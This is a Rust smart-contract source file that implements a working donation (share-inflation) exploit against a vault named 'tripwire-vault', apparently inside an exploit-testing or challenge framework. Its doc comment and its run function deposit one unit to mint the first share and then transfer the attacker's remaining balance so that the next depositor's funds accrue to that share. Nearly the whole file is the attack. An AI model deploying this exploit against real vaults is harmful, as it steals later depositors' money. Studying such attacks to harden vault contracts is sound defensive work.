use thruput_erc20_if::ERC20Client;
use thruput_sdk::*;
use tripwire::{Exploit, System};
use tripwire_vault::VaultClient;

/// The donation attack on `tripwire-vault`, which prices a share by what it holds.
///
/// It buys the empty vault's first share for one unit, so that one share is one unit. Then it
/// sends the vault everything else it has, which the vault counts as its own: one share is now
/// worth all of it, and a deposit of less buys no shares. The next depositor's money belongs to the
/// attacker's one share.
#[thruput_sdk::storage]
pub struct Donation {}

#[contract]
impl Exploit for Donation {
    fn run(&mut self, system: &System) {
        let (vault, token) = (system[0], system[1]);
        let me = get_current_address();
        let erc20 = ERC20Client::new(&token);
        let stake = erc20.get_balance_of(&me);

        erc20.adjust_allowance(&vault, 1);
        VaultClient::new(&vault).deposit(1);
        erc20.transfer(&vault, stake - 1);
    }
}
